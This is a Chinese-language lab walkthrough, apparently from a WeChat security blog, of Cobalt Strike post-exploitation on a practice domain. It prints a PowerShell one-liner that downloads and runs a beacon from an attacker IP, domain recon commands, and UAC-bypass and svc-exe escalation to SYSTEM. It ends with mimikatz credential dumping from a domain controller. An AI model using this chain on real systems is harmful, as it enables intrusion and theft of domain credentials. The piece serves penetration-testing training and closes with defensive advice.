原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247489737&idx=1&sn=ddfee512cbedd30b279e64ff171774fd&chksm=c018d2c1f76f5bd795b78dc49289da18f31bc8f0661a60a3968e70ee6bea4de2f5cb4ba4eadc

# 07 CS 上线之后呢？两步提权打到 SYSTEM，域控明文密码直接到手

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-11-21 22:00

![封面图](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_01.jpg)


![](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_02.png)

外网拿到 shell，很多人觉得渗透到这就算结束了。但对内网渗透来说，这只是刚进门：会话权限不够、不知道机器在不在域里、连域控在哪都摸不着，后面的信息收集和横向移动每一步都走不动。

这篇文章把 Cobalt Strike 上线之后的提权流程完整走一遍：powershell 一句话让靶机上线，几条命令判断域环境、定位域控，再按「先提管理员、再提 SYSTEM」的顺序把权限打满，最后 hash dump 加 mi

mikatz，直接把域控的账号密码拖走。

环境就是常见的靶场四件套：win7、Windows Server 2003、kali 攻击机和 win10 客户端。从第一个会话上线到 SYSTEM 权限、明文密码到手，每一步都有截图，照着就能复现。

## 一、让靶机上线：powershell 一句话与后门程序两条路

外网渗透拿 shell 的过程这里不展开，直接从 CS 建好监听器开始。kali 起服务端，win10 开客户端连上去：

![CS 服务端与客户端启动](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_03.png)

![CS 客户端连接服务端](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_04.png)

进到 CS 界面，打开监听器——怎么创建监听器就不重复了，往期视频里都有：

![进入 CS 主界面](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_05.png)

![查看已创建的监听器](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_06.png)

接着点开「攻击」，生成 powershell 一句话：

![攻击菜单生成 powershell](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_07.png)

选择之前建好的 test 监听器：

![选择 test 监听器](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_08.png)

![生成 powershell 上线命令](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_09.png)

开始攻击，拿到的一句话是这样的：

```
powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://192.168.222.131:80/a'))"
```

把这句话复制到靶机上执行：

![靶机执行 powershell 上线命令](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_10.png)

注意 Windows Server 2003 这台没装 powershell，一句话跑不起来，只能改走后门程序的路子——生成 exe 投上去：

![Windows Server 2003 无 powershell](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_11.png)

![生成后门程序](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_12.png)

点击运行程序：

![靶机运行后门程序](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_13.png)

程序已经跑起来了，回 CS 看有没有上线：

![CS 中确认靶机上线](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_14.png)

## 二、判断域环境：几条命令定位域控

靶机上线了，接下来进入会话做内网信息收集：

![打开会话查看主机信息](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_15.png)

成功查看到用户的主机信息。第一件事是判断这台机器在不在域内，几条命令就够：

```
shell wmic computersystem get domain    # 查域名
shell whoami /all                       # 当前用户与所属域
shell ipconfig /all                     # 看 DNS 后缀
shell net time /domain                  # 域控时间，连不上会报错
shell nslookup 域名                      # 解析域控 IP
```

用上面的命令查一圈：

![执行域探测命令](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_16.png)

发现确实存在域，域名为 zhian.com：

![确认域名为 zhian.com](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_17.png)

再确认另一台主机也在域内。接着分辨哪台是域控——`net time /domain` 这条命令最快，能连上时间服务的就是域控。先对 win7 输：

![对 win7 执行 net time](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_18.png)

访问不了。换另一台试试：

![对另一台执行 net time 成功](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_19.png)

通了，这台就是域控——也就是 Windows Server 2003。看一下拓扑图：

![当前网络拓扑](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_20.png)

## 三、两步提权：先拿管理员，再上 SYSTEM

两台机器都连上了，但权限都还不是 SYSTEM，接下来就是提权。提权的目的很直接：只有权限够高，才能做更深的信息收集、抓用户密码。

思路分两步走：先把普通权限提到管理员（zhian*），再把管理员提到 SYSTEM。

**第一步：uac-token-duplication 提到管理员。** 先建 SMB 监听试试，不行就换 TCP 监听（tcp1-test）配合 uac-token-duplication 模块，点开始。对准会话右键操作即可：

![准备提权操作](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_21.png)

![选择 tcp1 监听与 uac-token-duplication 模块](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_22.png)

![提权模块参数确认](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_23.png)

![执行提权](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_24.png)

可以看到 CS 里出现了新上线的 zhian* 会话——管理员权限到手。

**第二步：svc-exe 提到 SYSTEM。** 对 zhian* 进一步提权，选择 svc.exe 模块：

![选择 svc-exe 模块](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_25.png)

点击开始：

![执行 svc-exe 提权](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_26.png)

输入 `shell whoami` 验证：

![whoami 验证权限](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_27.png)

已经成功提到 SYSTEM。域控那台本来就是管理员权限，只差最后一步 SYSTEM——重复第二步，选 tcp 协议加 svc.exe 就可以：

![对域控执行同样提权](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_28.png)

域控也成功提到 SYSTEM，看一下拓扑图：

![提权完成后的网络拓扑](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_29.png)

## 四、收获时刻：域控 hash 与明文密码

权限打满，开始收网。先看域控的 hash：

![查看域控 hash](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_30.png)

再点 mimikatz 抓明文密码：

![mimikatz 抓取明文密码](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_31.png)

![明文密码抓取结果](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_32.png)

密码到手，剩下解密就是了。win7 那台也顺手抓一遍 hash：

![win7 抓取 hash](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_33.png)

![win7 用户信息](07_CS_上线之后呢？两步提权打到_SYSTEM，域控明文密码直接到手_img_34.png)

用户信息全部到手，实验结束。

## 写在最后

回头看这条链路：一句话上线 → 判域、定位域控 → uac-token-duplication 提管理员 → svc-exe 上 SYSTEM → hash 加 mimikatz 收密码。整条链没有多高深的技术，靠的是流程清晰、命令熟练——内网渗透的门槛从来不在单点技巧，而在每一步都做得干净利落。

对应到防御，重点也就三处：终端及时装补丁、拦掉 powershell 下载执行这类一句话上线手法；对 svc-exe 这种新建服务的行为做监控告警；域控账号密码定期轮换，避免一台沦陷、全域裸奔。
